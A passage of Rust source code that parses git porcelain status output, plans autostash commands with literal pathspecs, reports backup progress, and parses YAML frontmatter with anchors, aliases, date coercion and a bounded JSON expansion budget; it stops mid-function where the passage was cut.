pub fn parse_porcelain_z(stdout: &[u8]) -> Result<Vec<PorcelainRecord>, PorcelainError> {
    let mut fields = stdout.split(|byte| *byte == 0);
    let mut records = Vec::new();
    while let Some(field) = fields.next() {
        if field.is_empty() {
            continue;
        }
        if field.len() < 4 || field[2] != b' ' {
            return Err(PorcelainError::MalformedRecord);
        }
        let index_status = char::from(field[0]);
        let worktree_status = char::from(field[1]);
        let path = std::str::from_utf8(&field[3..])
            .map_err(|_| PorcelainError::InvalidUtf8)?
            .to_owned();
        let rename_or_copy =
            matches!(index_status, 'R' | 'C') || matches!(worktree_status, 'R' | 'C');
        let original_path = if rename_or_copy {
            let source = fields.next().ok_or(PorcelainError::MissingRenameSource)?;
            if source.is_empty() {
                return Err(PorcelainError::MissingRenameSource);
            }
            Some(
                std::str::from_utf8(source)
                    .map_err(|_| PorcelainError::InvalidUtf8)?
                    .to_owned(),
            )
        } else {
            None
        };
        records.push(PorcelainRecord {
            index_status,
            worktree_status,
            path,
            original_path,
        });
    }
    Ok(records)
}

/// Every changed path from a porcelain stream, keeping both sides of a rename whole.
///
/// # Errors
///
/// Returns [`PorcelainError`] when the stream is malformed.
pub fn local_change_paths(stdout: &[u8]) -> Result<Vec<String>, PorcelainError> {
    let mut paths = BTreeSet::new();
    for record in parse_porcelain_z(stdout)? {
        paths.insert(record.path);
        if let Some(source) = record.original_path {
            paths.insert(source);
        }
    }
    Ok(paths.into_iter().collect())
}

/// Tracked paths differing from HEAD, sorted and de-duplicated.
///
/// # Errors
///
/// Returns [`PorcelainError`] when the stream is malformed.
pub fn tracked_changes(stdout: &[u8]) -> Result<Vec<String>, PorcelainError> {
    local_change_paths(stdout)
}

/// Paths marked intent-to-add (`" A"` in the worktree column).
///
/// # Errors
///
/// Returns [`PorcelainError`] when the stream is malformed.
pub fn intent_to_add_paths(stdout: &[u8]) -> Result<Vec<String>, PorcelainError> {
    let mut paths = Vec::new();
    for record in parse_porcelain_z(stdout)? {
        if record.index_status == ' ' && record.worktree_status == 'A' {
            paths.push(record.path);
        }
    }
    Ok(paths)
}

const LOCAL_CHANGES_STATUS_ARGS: [&str; 7] = [
    "status",
    "--porcelain",
    "--ignored",
    "-z",
    "--no-renames",
    "--untracked-files=all",
    "--ignored=matching",
];

const UPDATE_STATUS_ARGS: [&str; 5] = [
    "status",
    "--porcelain",
    "-z",
    "--no-renames",
    "--untracked-files=normal",
];

const TRACKED_STATUS_ARGS: [&str; 5] = [
    "status",
    "--porcelain=v1",
    "-z",
    "--no-renames",
    "--untracked-files=no",
];

const PLUGIN_AUTOSTASH_STATUS_ARGS: [&str; 4] = ["status", "--porcelain", "-z", "--no-renames"];

/// Arguments for local plugin change inspection (renames disabled).
#[must_use]
pub fn local_changes_status_args() -> &'static [&'static str] {
    &LOCAL_CHANGES_STATUS_ARGS
}

/// Arguments for update autostash inspection (renames disabled).
#[must_use]
pub fn update_status_args() -> &'static [&'static str] {
    &UPDATE_STATUS_ARGS
}

/// Arguments for tracked-change inspection (renames disabled).
#[must_use]
pub fn tracked_status_args() -> &'static [&'static str] {
    &TRACKED_STATUS_ARGS
}

/// Arguments for plugin update autostash inspection (renames disabled).
#[must_use]
pub fn plugin_autostash_status_args() -> &'static [&'static str] {
    &PLUGIN_AUTOSTASH_STATUS_ARGS
}

/// Error building an autostash command plan.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum StashError {
    /// Porcelain parsing failed.
    Porcelain(PorcelainError),
    /// A path contained a NUL byte or was empty.
    InvalidPath(String),
}

impl fmt::Display for StashError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::Porcelain(error) => error.fmt(formatter),
            Self::InvalidPath(path) => write!(formatter, "invalid pathspec: {path}"),
        }
    }
}

impl std::error::Error for StashError {}

impl From<PorcelainError> for StashError {
    fn from(error: PorcelainError) -> Self {
        Self::Porcelain(error)
    }
}

/// Literal git pathspec for one exact path, so glob characters such as `[m].py` cannot pull in
/// unrelated files and a leading `:` cannot be interpreted as a magic pathspec.
///
/// # Errors
///
/// Returns [`StashError`] when the path is empty or contains a NUL byte.
pub fn literal_pathspec(path: &str) -> Result<String, StashError> {
    if path.is_empty() || path.contains('\0') {
        return Err(StashError::InvalidPath(path.to_owned()));
    }
    Ok(format!(":(literal){path}"))
}

/// `git add --` command staging intent-to-add paths by exact literal pathspec.
///
/// # Errors
///
/// Returns [`StashError`] when any path is invalid.
pub fn stage_intent_to_add_args(paths: &[String]) -> Result<Vec<String>, StashError> {
    let mut command = vec!["add".to_owned(), "--".to_owned()];
    for path in paths {
        command.push(literal_pathspec(path)?);
    }
    Ok(command)
}

/// Commands needed before `git stash push`: promote intent-to-add entries (if any) by exact
/// literal pathspec, then push the autostash.
///
/// # Errors
///
/// Returns [`StashError`] when the porcelain stream or a path is invalid.
pub fn autostash_plan(
    porcelain_z: &[u8],
    stash_message: &str,
) -> Result<Vec<Vec<String>>, StashError> {
    let intent_to_add = intent_to_add_paths(porcelain_z)?;
    let mut commands = Vec::new();
    if !intent_to_add.is_empty() {
        commands.push(stage_intent_to_add_args(&intent_to_add)?);
    }
    commands.push(vec![
        "stash".to_owned(),
        "push".to_owned(),
        "--include-untracked".to_owned(),
        "-m".to_owned(),
        stash_message.to_owned(),
    ]);
    Ok(commands)
}

/// Autostash plan with the plugin update message.
///
/// # Errors
///
/// Returns [`StashError`] when the porcelain stream or a path is invalid.
pub fn plugin_autostash_plan(porcelain_z: &[u8]) -> Result<Vec<Vec<String>>, StashError> {
    autostash_plan(porcelain_z, "hermes-plugin-update-autostash")
}

/// Default backup progress reporting interval in seconds.
pub const BACKUP_PROGRESS_SECONDS: u64 = 60;

fn format_bytes(bytes: u64) -> String {
    if bytes < 1024 {
        return format!("{bytes} B");
    }
    let units = ["KB", "MB", "GB", "TB"];
    #[allow(clippy::cast_precision_loss)]
    let mut value = bytes as f64 / 1024.0;
    let mut unit = units[0];
    for candidate in units.iter().skip(1) {
        if value < 1024.0 {
            break;
        }
        value /= 1024.0;
        unit = *candidate;
    }
    format!("{value:.1} {unit}")
}

/// Tracks per-file staged bytes and reports only monotonic growth.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct BackupProgress {
    /// Last observed size per staged file path.
    seen: BTreeMap<PathBuf, u64>,
}

impl BackupProgress {
    /// New tracker.
    #[must_use]
    pub fn new() -> Self {
        Self::default()
    }

    /// Observe one sample and return a progress line only when at least one file grew and output
    /// is ready. Sizes that shrank, vanished, or stayed flat emit nothing.
    #[must_use]
    pub fn poll(
        &mut self,
        sizes: &BTreeMap<PathBuf, u64>,
        elapsed: Duration,
        output_ready: bool,
    ) -> Option<String> {
        let grew = sizes
            .iter()
            .any(|(path, size)| *size > self.seen.get(path).copied().unwrap_or(0));
        for (path, size) in sizes {
            self.seen.insert(path.clone(), *size);
        }
        if !grew || !output_ready {
            return None;
        }
        let saved = sizes
            .iter()
            .filter(|(path, _)| {
                path.file_name().and_then(|name| name.to_str()) == Some("archive.partial")
            })
            .map(|(_, size)| *size)
            .fold(0_u64, u64::saturating_add);
        let total_seconds = elapsed.as_secs();
        let minutes = total_seconds / 60;
        let seconds = total_seconds % 60;
        Some(format!(
            "  ... still backing up after {minutes}m {seconds:02}s ({} saved so far)",
            format_bytes(saved)
        ))
    }
}

/// Byte sizes of each active staged payload file, keyed per path (never aggregated across stages).
#[must_use]
pub fn active_staging_sizes(stages: &[PathBuf], payloads: &[&str]) -> BTreeMap<PathBuf, u64> {
    let mut sizes = BTreeMap::new();
    for stage in stages {
        for payload in payloads {
            let path = stage.join(payload);
            if let Ok(metadata) = fs::symlink_metadata(&path) {
                sizes.insert(path, metadata.len());
            }
        }
    }
    sizes
}

/// Whether standard output accepts a line without blocking.
///
/// Linux uses a zero-timeout poll of stdout; other targets, including Windows, fall back to true
/// just as the upstream guard does when it cannot ask a descriptor.
#[cfg(target_os = "linux")]
#[must_use]
pub fn stdout_accepts_output() -> bool {
    use std::os::fd::AsFd as _;

    use rustix::event::{PollFd, PollFlags, Timespec, poll};

    let stdout = std::io::stdout();
    let fd = stdout.as_fd();
    let mut descriptors = [PollFd::new(
        &fd,
        PollFlags::OUT | PollFlags::ERR | PollFlags::HUP,
    )];
    let timeout = Timespec {
        tv_sec: 0,
        tv_nsec: 0,
    };
    match poll(&mut descriptors, Some(&timeout)) {
        Ok(_) => descriptors[0]
            .revents()
            .intersects(PollFlags::OUT | PollFlags::ERR | PollFlags::HUP),
        Err(_) => true,
    }
}

/// Whether standard output accepts a line without blocking (non-Linux fallback).
#[cfg(not(target_os = "linux"))]
#[must_use]
pub fn stdout_accepts_output() -> bool {
    true
}

/// Identifier for one YAML graph node.
pub type YamlNodeId = usize;

/// One YAML node before temporal coercion; aliases share node identifiers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum YamlNode {
    /// Null scalar.
    Null,
    /// Boolean scalar.
    Bool(bool),
    /// Numeric scalar kept as text.
    Number(String),
    /// Quoted or plain string scalar.
    String(String),
    /// Unquoted date scalar (`YYYY-MM-DD`).
    Date(String),
    /// Unquoted date-time scalar in ISO form.
    DateTime(String),
    /// Sequence of child node identifiers.
    Sequence(Vec<YamlNodeId>),
    /// Mapping of key node identifiers to value node identifiers.
    Mapping(Vec<(YamlNodeId, YamlNodeId)>),
}

/// Arena of YAML nodes and anchor names.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct YamlNodeStore {
    nodes: Vec<YamlNode>,
    anchors: BTreeMap<String, YamlNodeId>,
}

impl YamlNodeStore {
    /// Empty store.
    #[must_use]
    pub fn new() -> Self {
        Self::default()
    }

    /// Read one node.
    #[must_use]
    pub fn node(&self, id: YamlNodeId) -> Option<&YamlNode> {
        self.nodes.get(id)
    }

    fn alloc(&mut self, node: YamlNode) -> YamlNodeId {
        let id = self.nodes.len();
        self.nodes.push(node);
        id
    }

    fn set_node(&mut self, id: YamlNodeId, node: YamlNode) -> Result<(), TemporalError> {
        let slot = self
            .nodes
            .get_mut(id)
            .ok_or(TemporalError::UnknownNode(id))?;
        *slot = node;
        Ok(())
    }

    fn copy_node_into(
        &mut self,
        target: YamlNodeId,
        source: YamlNodeId,
    ) -> Result<(), TemporalError> {
        let node = self
            .node(source)
            .cloned()
            .ok_or(TemporalError::UnknownNode(source))?;
        self.set_node(target, node)
    }
}

/// Identifier for one coerced node.
pub type CoercedNodeId = usize;

/// One coerced node; dates and date-times have become ISO strings.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CoercedNode {
    /// Null scalar.
    Null,
    /// Boolean scalar.
    Bool(bool),
    /// Numeric scalar text.
    Number(String),
    /// String scalar.
    String(String),
    /// Sequence of coerced node identifiers.
    Sequence(Vec<CoercedNodeId>),
    /// Mapping with string keys (temporal keys coerced to ISO strings).
    Mapping(Vec<(String, CoercedNodeId)>),
}

/// Converted frontmatter graph that preserves shared alias identity.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CoercedGraph {
    nodes: Vec<CoercedNode>,
    root: CoercedNodeId,
    conversions: usize,
}

impl CoercedGraph {
    /// Root node identifier.
    #[must_use]
    pub fn root(&self) -> CoercedNodeId {
        self.root
    }

    /// Read one coerced node.
    #[must_use]
    pub fn node(&self, id: CoercedNodeId) -> Option<&CoercedNode> {
        self.nodes.get(id)
    }

    /// Number of nodes converted (each shared source node counted once).
    #[must_use]
    pub fn conversions(&self) -> usize {
        self.conversions
    }

    /// Number of allocated coerced nodes.
    #[must_use]
    pub fn node_count(&self) -> usize {
        self.nodes.len()
    }

    /// Look up a mapping field by key.
    #[must_use]
    pub fn field(&self, object: CoercedNodeId, key: &str) -> Option<CoercedNodeId> {
        let CoercedNode::Mapping(entries) = self.node(object)? else {
            return None;
        };
        entries
            .iter()
            .find(|(entry_key, _)| entry_key == key)
            .map(|(_, value)| *value)
    }

    /// Sequence items of a sequence node.
    #[must_use]
    pub fn sequence_items(&self, id: CoercedNodeId) -> Option<&[CoercedNodeId]> {
        match self.node(id)? {
            CoercedNode::Sequence(items) => Some(items),
            _ => None,
        }
    }

    /// String value of a string node.
    #[must_use]
    pub fn string_value(&self, id: CoercedNodeId) -> Option<&str> {
        match self.node(id)? {
            CoercedNode::String(value) => Some(value),
            _ => None,
        }
    }

    /// Expand to JSON with a bounded node budget so a deeply shared alias graph cannot blow up.
    ///
    /// # Errors
    ///
    /// Returns [`TemporalError`] on an unknown node or expansion past the default budget.
    pub fn to_json(&self, id: CoercedNodeId) -> Result<Value, TemporalError> {
        let mut budget = 100_000_usize;
        self.to_json_inner(id, &mut budget)
    }

    fn to_json_inner(&self, id: CoercedNodeId, budget: &mut usize) -> Result<Value, TemporalError> {
        if *budget == 0 {
            return Err(TemporalError::ExpansionLimit);
        }
        *budget -= 1;
        match self.node(id).ok_or(TemporalError::UnknownNode(id))? {
            CoercedNode::Null => Ok(Value::Null),
            CoercedNode::Bool(value) => Ok(Value::Bool(*value)),
            CoercedNode::Number(text) => {
                Ok(serde_json::from_str::<Value>(text)
                    .unwrap_or_else(|_| Value::String(text.clone())))
            }
            CoercedNode::String(text) => Ok(Value::String(text.clone())),
            CoercedNode::Sequence(items) => {
                let mut values = Vec::with_capacity(items.len());
                for item in items {
                    values.push(self.to_json_inner(*item, budget)?);
                }
                Ok(Value::Array(values))
            }
            CoercedNode::Mapping(entries) => {
                let mut object = JsonMap::new();
                for (key, value) in entries {
                    object.insert(key.clone(), self.to_json_inner(*value, budget)?);
                }
                Ok(Value::Object(object))
            }
        }
    }
}

/// Error parsing or coercing frontmatter temporal values.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TemporalError {
    /// The document has no frontmatter block.
    MissingFrontmatter,
    /// The frontmatter block or YAML subset is malformed.
    MalformedFrontmatter(String),
    /// An alias named an unknown anchor.
    UnknownAnchor(String),
    /// A node identifier did not exist.
    UnknownNode(YamlNodeId),
    /// A YAML alias graph contained a cycle.
    Cycle(YamlNodeId),
    /// A mapping key was not scalar.
    InvalidMappingKey(CoercedNodeId),
    /// JSON expansion exceeded its node budget.
    ExpansionLimit,
}

impl fmt::Display for TemporalError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Self::MissingFrontmatter => formatter.write_str("missing frontmatter block"),
            Self::MalformedFrontmatter(detail) => {
                write!(formatter, "malformed frontmatter: {detail}")
            }
            Self::UnknownAnchor(name) => write!(formatter, "unknown YAML anchor '{name}'"),
            Self::UnknownNode(id) => write!(formatter, "unknown YAML node {id}"),
            Self::Cycle(id) => write!(formatter, "cyclic YAML alias at node {id}"),
            Self::InvalidMappingKey(id) => write!(formatter, "non-scalar mapping key at node {id}"),
            Self::ExpansionLimit => formatter.write_str("YAML expansion exceeded its node budget"),
        }
    }
}

impl std::error::Error for TemporalError {}

/// Coerced frontmatter document and Markdown body.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedTemporalFrontmatter {
    /// Coerced node graph.
    pub document: CoercedGraph,
    /// Markdown body after the closing fence.
    pub body: String,
}

#[derive(Debug, Clone, Copy)]
struct YamlLine<'a> {
    indent: usize,
    text: &'a str,
}

fn strip_yaml_inline_comment(text: &str) -> &str {
    let bytes = text.as_bytes();
    let mut quote = None;
    let mut escape = false;
    for (index, byte) in bytes.iter().copied().enumerate() {
        if let Some(active) = quote {
            if escape {
                escape = false;
                continue;
            }
            if byte == b'\\' && active == b'"' {
                escape = true;
                continue;
            }
            if byte == active {
                quote = None;
            }
            continue;
        }
        match byte {
            b'"' | b'\'' => quote = Some(byte),
            b'#' if index == 0
                || bytes
                    .get(index.saturating_sub(1))
                    .is_some_and(u8::is_ascii_whitespace) =>
            {
                return text.get(..index).unwrap_or_default();
            }
            _ => {}
        }
    }
    text
}

struct FrontmatterParser<'a> {
    store: YamlNodeStore,
    lines: Vec<YamlLine<'a>>,
    pos: usize,
}

impl<'a> FrontmatterParser<'a> {
    fn new(yaml: &'a str) -> Self {
        let mut lines = Vec::new();
        for segment in yaml.split('\n') {
            let line = segment.strip_suffix('\r').unwrap_or(segment);
            if line.trim().is_empty() || line.trim_start().starts_with('#') {
                continue;
            }
            let indent = line.bytes().take_while(|byte| *byte == b' ').count();
            let text = strip_yaml_inline_comment(line.get(indent..).unwrap_or_default()).trim_end();
            if !text.is_empty() {
                lines.push(YamlLine { indent, text });
            }
        }
        Self {
            store: YamlNodeStore::new(),
            lines,
            pos: 0,
        }
    }

    fn parse(mut self) -> Result<(YamlNodeStore, YamlNodeId), TemporalError> {
        if self.lines.get(self.pos).is_none() {
            let id = self.store.alloc(YamlNode::Null);
            return Ok((self.store, id));
        }
        let indent = self.lines.get(self.pos).map_or(0, |line| line.indent);
        let root = self.parse_block(indent)?;
        Ok((self.store, root))
    }

    fn parse_block(&mut self, indent: usize) -> Result<YamlNodeId, TemporalError> {
        let Some(line) = self.lines.get(self.pos).copied() else {
            return Ok(self.store.alloc(YamlNode::Null));
        };
        if is_sequence_line(line.text) {
            self.parse_sequence(indent)
        } else {
            self.parse_mapping(indent)
        }
    }

    fn parse_sequence(&mut self, indent: usize) -> Result<YamlNodeId, TemporalError> {
        let sequence_id = self.store.alloc(YamlNode::Sequence(Vec::new()));
        while let Some(line) = self.lines.get(self.pos).copied() {
            if line.indent != indent || !is_sequence_line(line.text) {
                break;
            }
            let rest = if line.text == "-" {
                ""
            } else {
                line.text.get(2..).unwrap_or_default()
            };
            self.pos = self.pos.saturating_add(1);
            let item = self.parse_value(rest, indent, true)?;
            if let Some(YamlNode::Sequence(items)) = self.store.nodes.get_mut(sequence_id) {
                items.push(item);
            }
        }
        Ok(sequence_id)
    }

    fn parse_mapping(&mut self, indent: usize) -> Result<YamlNodeId, TemporalError> {
        let mapping_id = self.store.alloc(YamlNode::Mapping(Vec::new()));
        while let Some(line) = self.lines.get(self.pos).copied() {
            if line.indent != indent || is_sequence_line(line.text) {
                break;
            }
            let (key_text, value_text) = split_mapping_entry(line.text).ok_or_else(|| {
                TemporalError::MalformedFrontmatter(format!(
                    "expected key: value near '{}'",
                    line.text
                ))
            })?;
            self.pos = self.pos.saturating_add(1);
            let key = self.parse_key_node(key_text);
            let value = self.parse_value(value_text, indent, true)?;
            if let Some(YamlNode::Mapping(entries)) = self.store.nodes.get_mut(mapping_id) {
                entries.push((key, value));
            }
        }
        Ok(mapping_id)
    }

    fn parse_key_node(&mut self, text: &str) -> YamlNodeId {
        let trimmed = text.trim();
        if let Some(unquoted) = unquote_scalar(trimmed) {
            return self.store.alloc(YamlNode::String(unquoted));
        }
        if is_date_literal(trimmed) {
            return self.store.alloc(YamlNode::Date(trimmed.to_owned()));
        }
        if let Some(datetime) = normalize_datetime_literal(trimmed) {
            return self.store.alloc(YamlNode::DateTime(datetime));
        }
        if is_number_literal(trimmed) {
            return self.store.alloc(YamlNode::Number(trimmed.to_owned()));
        }
        if trimmed.eq_ignore_ascii_case("true") {
            return self.store.alloc(YamlNode::Bool(true));
        }
        if trimmed.eq_ignore_ascii_case("false") {
            return self.store.alloc(YamlNode::Bool(false));
        }
        self.store.alloc(YamlNode::String(trimmed.to_owned()))
    }

    fn parse_value(
        &mut self,
        text: &str,
        parent_indent: usize,
        allow_nested: bool,
    ) -> Result<YamlNodeId, TemporalError> {
        let trimmed = text.trim();
        if trimmed.is_empty() {
            if allow_nested
                && self
                    .lines
                    .get(self.pos)
                    .is_some_and(|line| line.indent > parent_indent)
            {
                let next_indent = self
                    .lines
                    .get(self.pos)
                    .map_or(parent_indent, |line| line.indent);
                return self.parse_block(next_indent);
            }
            return Ok(self.store.alloc(YamlNode::Null));
        }
        if let Some(remainder) = trimmed.strip_prefix('&') {
            let (name, rest) = split_anchor_head(remainder)?;
            let anchor_id = self.store.alloc(YamlNode::Null);
            self.store.anchors.insert(name.to_owned(), anchor_id);
            let rest = rest.trim();
            if rest.is_empty() {
                if allow_nested
                    && self
                        .lines
                        .get(self.pos)
                        .is_some_and(|line| line.indent > parent_indent)
                {
                    let next_indent = self
                        .lines
                        .get(self.pos)
                        .map_or(parent_indent, |line| line.indent);
                    let child = self.parse_block(next_indent)?;
                    self.store.copy_node_into(anchor_id, child)?;
                }
                return Ok(anchor_id);
            }
            self.parse_inline_into(anchor_id, rest)?;
            return Ok(anchor_id);
        }
        if let Some(alias) = trimmed.strip_prefix('*') {
            let name = alias.trim();
            return self
                .store
                .anchors
                .get(name)
                .copied()
                .ok_or_else(|| TemporalError::UnknownAnchor(name.to_owned()));
        }
        self.parse_unprefixed_value(trimmed)
    }

    fn parse_unprefixed_value(&mut self, text: &str) -> Result<YamlNodeId, TemporalError> {
        if text.starts_with('[') {
            let id = self.store.alloc(YamlNode::Sequence(Vec::new()));
            self.parse_flow_sequence_into(id, text)?;
            return Ok(id);
        }
        if text.starts_with('{') {
            let id = self.store.alloc(YamlNode::Mapping(Vec::new()));
            self.parse_flow_mapping_into(id, text)?;
            return Ok(id);
        }
        if let Some(unquoted) = unquote_scalar(text) {
            return Ok(self.store.alloc(YamlNode::String(unquoted)));
        }
        if text.eq_ignore_ascii_case("null") || text == "~" {
            return Ok(self.store.alloc(YamlNode::Null));
        }
        if text.eq_ignore_ascii_case("true") {
            return Ok(self.store.alloc(YamlNode::Bool(true)));
        }
        if text.eq_ignore_ascii_case("false") {
            return Ok(self.store.alloc(YamlNode::Bool(false)));
        }
        if is_date_literal(text) {
            return Ok(self.store.alloc(YamlNode::Date(text.to_owned())));
        }
        if let Some(datetime) = normalize_datetime_literal(text) {
            return Ok(self.store.alloc(YamlNode::DateTime(datetime)));
        }
        if is_number_literal(text) {
            return Ok(self.store.alloc(YamlNode::Number(text.to_owned())));
        }
        Ok(self.store.alloc(YamlNode::String(text.to_owned())))
    }

    fn parse_inline_into(&mut self, id: YamlNodeId, text: &str) -> Result<(), TemporalError> {
        let trimmed = text.trim();
        if trimmed.starts_with('[') {
            self.parse_flow_sequence_into(id, trimmed)
        } else if trimmed.starts_with('{') {
            self.parse_flow_mapping_into(id, trimmed)
        } else if let Some(alias) = trimmed.strip_prefix('*') {
            let source = self
                .store
                .anchors
                .get(alias.trim())
                .copied()
                .ok_or_else(|| TemporalError::UnknownAnchor(alias.trim().to_owned()))?;
            self.store.copy_node_into(id, source)
        } else if trimmed.starts_with('&') {
            let other = self.parse_value(trimmed, 0, false)?;
            self.store.copy_node_into(id, other)
        } else {
            let scalar = if let Some(unquoted) = unquote_scalar(trimmed) {
                YamlNode::String(unquoted)
            } else if trimmed.eq_ignore_ascii_case("null") || trimmed == "~" {
                YamlNode::Null
            } else if trimmed.eq_ignore_ascii_case("true") {
                YamlNode::Bool(true)
            } else if trimmed.eq_ignore_ascii_case("false") {
                YamlNode::Bool(false)
            } else if is_date_literal(trimmed) {
                YamlNode::Date(trimmed.to_owned())
            } else if let Some(datetime) = normalize_datetime_literal(trimmed) {
                YamlNode::DateTime(datetime)
            } else if is_number_literal(trimmed) {
                YamlNode::Number(trimmed.to_owned())
            } else {
                YamlNode::String(trimmed.to_owned())
            };
            self.store.set_node(id, scalar)
        }
    }

    fn parse_flow_sequence_into(
        &mut self,
        id: YamlNodeId,
        text: &str,
    ) -> Result<(), TemporalError> {
        let inner = text
            .strip_prefix('[')
            .and_then(|rest| rest.strip_suffix(']'))
            .ok_or_else(|| {
                TemporalError::MalformedFrontmatter("unterminated flow sequence".to_owned())
            })?;
        let items = split_flow_items(inner)?;
        let mut children = Vec::new();
        for item in items {
            let trimmed = item.trim();
            if trimmed.is_empty() {
                continue;
            }
            children.push(self.parse_value(trimmed, 0, false)?);
        }
        self.store.set_node(id, YamlNode::Sequence(children))
    }

    fn parse_flow_mapping_into(&mut self, id: YamlNodeId, text: &str) -> Result<(), TemporalError> {
        let inner = text
            .strip_prefix('{')
            .and_then(|rest| rest.strip_suffix('}'))
            .ok_or_else(|| {
                TemporalError::MalformedFrontmatter("unterminated flow mapping".to_owned())
            })?;
        let items = split_flow_items(inner)?;
        let mut entries = Vec::new();
        for item in items {
            let trimmed = item.trim();
            if trimmed.is_empty() {
                continue;
            }
            let (key_text, value_text) = split_mapping_entry(trimmed).ok_or_else(|| {
                TemporalError::MalformedFrontmatter(format!(
                    "expected key: value in flow mapping near '{trimmed}'"
                ))
            })?;
            let key = self.parse_key_node(key_text);
            let value = self.parse_value(value_text, 0, false)?;
            entries.push((key, value));
        }
        self.store.set_node(id, YamlNode::Mapping(entries))
    }
}

fn is_sequence_line(text: &str) -> bool {
    text == "-" || text.starts_with("- ")
}

fn split_anchor_head(remainder: &str) -> Result<(&str, &str), TemporalError> {
    let end = remainder
        .char_indices()
        .find(|(_, character)| character.is_whitespace() || matches!(character, '[' | '{'))
        .map_or(remainder.len(), |(index, _)| index);
    let name = &remainder[..end];
    if name.is_empty() {
        return Err(TemporalError::MalformedFrontmatter(
            "empty YAML anchor name".to_owned(),
        ));
    }
    Ok((name, &remainder[end..]))
}

fn split_mapping_entry(text: &str) -> Option<(&str, &str)> {
    let bytes = text.as_bytes();
    let mut quote = None;
    let mut escape = false;
    let mut depth = 0_usize;
    for (index, byte) in bytes.iter().copied().enumerate() {
        if let Some(active) = quote {
            if escape {
                escape = false;
                continue;
            }
            if byte == b'\\' && active == b'"' {
                escape = true;
                continue;
            }
            if byte == active {
                quote = None;
            }
            continue;
        }
        match byte {
            b'"' | b'\'' => quote = Some(byte),
            b'[' | b'{' => depth = depth.saturating_add(1),
            b']' | b'}' => depth = depth.saturating_sub(1),
            b':' if depth == 0 => {
                return Some((&text[..index], &text[index + 1..]));
            }
            _ => {}
        }
    }
    None
}

fn split_flow_items(input: &str) -> Result<Vec<&str>, TemporalError> {
    let mut items = Vec::new();
    let mut start = 0_usize;
    let mut depth = 0_usize;
    let mut quote = None;
    let mut escape = false;
    for (index, byte) in input.bytes().enumerate() {
        if let Some(active) = quote {
            if escape {
                escape = false;
                continue;
            }
            if byte == b'\\' && active == b'"' {
                escape = true;
                continue;
            }
            if byte == active {
                quote = None;
            }
            continue;
        }
        match byte {
            b'"' | b'\'' => quote = Some(byte),
            b'[' | b'{' => depth = depth.saturating_add(1),
            b']' | b'}' => {
                if depth == 0 {
                    return Err(TemporalError::MalformedFrontmatter(
                        "unbalanced flow collection".to_owned(),
                    ));
                }
                depth -= 1;
            }
            b',' if depth == 0 => {
                items.push(&input[start..index]);
                start = index.saturating_add(1);
            }
            _ => {}
        }
    }
    if quote.is_some() || depth != 0 {
        return Err(TemporalError::MalformedFrontmatter(
            "unterminated flow collection".to_owned(),
        ));
    }
    items.push(&input[start..]);
    Ok(items)
}

fn unquote_scalar(text: &str) -> Option<String> {
    let bytes = text.as_bytes();
    if bytes.len() < 2 {
        return None;
    }
    let first = bytes[0];
    let last = bytes[bytes.len() - 1];
    if first != last || !matches!(first, b'"' | b'\'') {
        return None;
    }
    let inner = &text[1..bytes.len() - 1];
    if first == b'\'' {
        return Some(inner.replace("''", "'"));
    }
    let mut out = String::new();
    let mut chars = inner.chars();
    while let Some(character) = chars.next() {
        if character == '\\' {
            match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push('\t'),
                Some('r') => out.push('\r'),
                Some(other) => out.push(other),
                None => out.push('\\'),
            }
        } else {
            out.push(character);
        }
    }
    Some(out)
}

fn is_date_literal(text: &str) -> bool {
    let bytes = text.as_bytes();
    bytes.len() == 10
        && bytes[4] == b'-'
        && bytes[7] == b'-'
        && [0, 1, 2, 3, 5, 6, 8, 9]
            .iter()
            .all(|index| bytes.get(*index).is_some_and(u8::is_ascii_digit))
}

fn is_two_digits(bytes: &[u8], index: usize) -> bool {
    bytes.get(index).is_some_and(u8::is_ascii_digit)
        && bytes.get(index + 1).is_some_and(u8::is_ascii_digit)
}

fn digits_value(bytes: &[u8], index: usize) -> Option<u32> {
    let first = (*bytes.get(index)?).checked_sub(b'0')?;
    let second = (*bytes.get(index + 1)?).checked_sub(b'0')?;
    if first > 9 || second > 9 {
        return None;
    }
    Some(u32::from(first) * 10 + u32::from(second))
}

fn normalize_datetime_literal(text: &str) -> Option<String> {
    let date_prefix = text.get(..10)?;
    if text.len() < 19 || !is_date_literal(date_prefix) {
        return None;
    }
    let bytes = text.as_bytes();
    if bytes.get(10) != Some(&b' ') && bytes.get(10) != Some(&b'T') {
        return None;
    }
    if bytes.get(13) != Some(&b':') || bytes.get(16) != Some(&b':') {
        return None;
    }
    if !is_two_digits(bytes, 11) || !is_two_digits(bytes, 14) || !is_two_digits(bytes, 17) {
        return None;
    }
    let hour = digits_value(bytes, 11)?;
    let minute = digits_value(bytes, 14)?;
    let second = digits_value(bytes, 17)?;
    if hour > 23 || minute > 59 || second > 60 {
        return None;
    }
    let mut index = 19_usize;
    if bytes.get(index) == Some(&b'.') {
        index += 1;
        let start = index;
        while bytes.get(index).is_some_and(u8::is_ascii_digit) {
            index += 1;
        }
        if index == start {
            return None;
        }
    }
    if let Some(&suffix) = bytes.get(index) {
        if suffix == b'Z' || suffix == b'z' {
            index += 1;
        } else if suffix == b'+' || suffix == b'-' {
            if !is_two_digits(bytes, index + 1)
                || bytes.get(index + 3) != Some(&b':')
                || !is_two_digits(bytes, index + 4)
            {
                return None;
            }
            index += 6;
        } else {
            return None;
        }
    }
    if index != bytes.len() {
        return None;
    }
    let tail = text.get(11..)?;
    let mut normalized = String::with_capacity(text.len());
    normalized.push_str(date_prefix);
    normalized.push('T');
    normalized.push_str(tail);
    Some(normalized)
}

fn is_number_literal(text: &str) -> bool {
    if !text.bytes().any(|byte| byte.is_ascii_digit()) {
        return false;
    }
    text.parse::<i64>().is_ok() || text.parse::<f64>().is_ok()
}

fn split_frontmatter_block(raw: &str) -> Result<(&str, &str), TemporalError> {
    let content = raw.strip_prefix('\u{feff}').unwrap_or(raw);
    let mut segments = content.split_inclusive('\n');
